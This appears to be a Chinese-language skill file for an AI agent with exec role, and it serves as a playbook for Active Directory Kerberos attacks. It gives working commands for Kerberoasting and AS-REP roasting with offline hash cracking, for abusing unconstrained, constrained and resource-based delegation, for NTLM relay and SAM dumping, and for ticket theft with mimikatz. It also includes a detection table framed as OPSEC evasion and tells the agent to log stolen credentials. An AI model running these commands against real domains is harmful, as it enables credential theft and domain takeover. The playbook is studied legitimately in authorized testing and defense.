---
name: ad-kerberos
description: 【域渗透】Kerberos 攻击：Kerberoasting/AS-REP Roasting/委派滥用/NTLM relay + 检测告警对照
whenToUse: 域内要提权到高权限账号、发现 SPN 账号或强制委派时
role: exec
category: AD
tags: [ad, kerberos, kerberoast, asrep, delegation, ntlm-relay]
enabled: true
---

# Kerberos 攻击

Kerberos 攻击的本质：拿「能用当前凭据请求的加密材料」，离线破解或直接复用。先枚举，后选择成本最低的一条。

## 1. Kerberoasting（最优先）

有 SPN 的账号（服务账号）的 TGS 可用普通域用户身份请求，离线爆破。

```bash
# 枚举 + 请求 TGS
GetUserSPNs.py -dc-ip <dc_ip> <domain>/<user>:<pass> -request -outputfile spns.txt
# 或 Rubeus（靶机内）
Rubeus.exe kerberoast /outfile:hashes.txt
# 离线破解
hashcat -m 13100 spns.txt wordlist.txt
john --format=krb5tgs spns.txt --wordlist=wordlist.txt
```

- 优先找高价值 SPN：`sqlsvc`、`iis_svc`、`svc-*`、`mssql*`。
- 破出来的可能是明文，直接 `credential_add`。
- 检测：**Event 4769**（Kerberos 服务票据请求，加密类型 0x17=RC4 才可疑）。

## 2. AS-REP Roasting（无预认证账号）

```bash
# 枚举不需要预认证的账号
GetNPUsers.py <domain>/ -usersfile users.txt -dc-ip <dc_ip> -no-pass -format hashcat
# 或
GetNPUsers.py <domain>/<user>:<pass> -dc-ip <dc_ip> -request
hashcat -m 18200 asrep.txt wordlist.txt
```

- 前提：账号 `DONT_REQUIRE_PREAUTH` 被设置。
- 检测：**Event 4768**（加密类型 0x17）。

## 3. 委派滥用

三种委派，优先级从高到低：

- **无约束委派（Unconstrained）**：能抓到域管 TGT（配合打印机 bug / 强制认证）。
  ```bash
  netexec ldap <dc_ip> -u <user> -p <pass> -M maq  # 看 machine account quota
  # 目标机抓 TGT：
  Rubeus.exe monitor /interval:5 /nowrap
  ```
- **约束委派（Constrained）**：服务账号能 impersonate 指定 SPN，拿到该账号的 TGS。
  ```bash
  Rubeus.exe s4u /user:<svc> /rc4:<hash> /impersonateuser:administrator /msdsspn:cifs/dc
  ```
- **基于资源的约束委派（RBCD）**：能写目标机 `msDS-AllowedToActOnBehalfOfOtherIdentity` → 假机器账号 S4U。
  ```bash
  # 建机器账号 + 配 RBCD + S4U2Self
  impacket-rbcd -delegate-to <target>$ -dc-ip <dc_ip> -action write <domain>/<user>:<pass>
  impacket-getST -spn cifs/<target> -impersonate administrator <domain>/<fake>$:<pass>
  ```

## 4. NTLM relay（非 Kerberos 但常伴生）

```bash
# 找不签 SMB 的主机
netexec smb <cidr> --gen-relay-list relay.txt
# 中继（ldap 中继到可 RBCD 的目标）
impacket-ntlmrelayx -tf relay.txt -smb2support --no-wcf-server -t ldap://<dc_ip> --delegate-access
# 或直接 dump SAM
impacket-ntlmrelayx -tf relay.txt -smb2support -i
```

- 强制认证触发：打印机 bug（`SpoolSample.py <target> <attacker>`）、PetitPotam。
- 检测：**Event 4624/4625**（大量失败后成功）、MDI 的 relay 告警。

## 5. 票据生命周期（记账用）

- TGT 默认 10h，TGS 由目标服务决定。
- 抓票：`mimikatz sekurlsa::tickets /export` 或 `Rubeus dump`。
- 换票：`Rubeus renew /ticket:xxx`；票据到期前要么续期要么落盘记 `access_session`。
- 每张票记 `credential_add`（secret_type=kerberos_ticket，secret_ref=票据文件/路径）。

## 6. 检测对照（OPSEC 用）

| 攻击 | 关键 Event | 备注 |
| --- | --- | --- |
| Kerberoast | 4769 加密类型 0x17 | 现代域用 AES 加密，0x17 才可疑 |
| AS-REP | 4768 加密类型 0x17 | 无预认证账号本来就是 4768 |
| S4U | 4769 含 `S4U2Self` | 看服务票据里的 S4U 标志 |
| relay | 4624/4625 暴增 | 配合 MDI 的 relay 检测 |
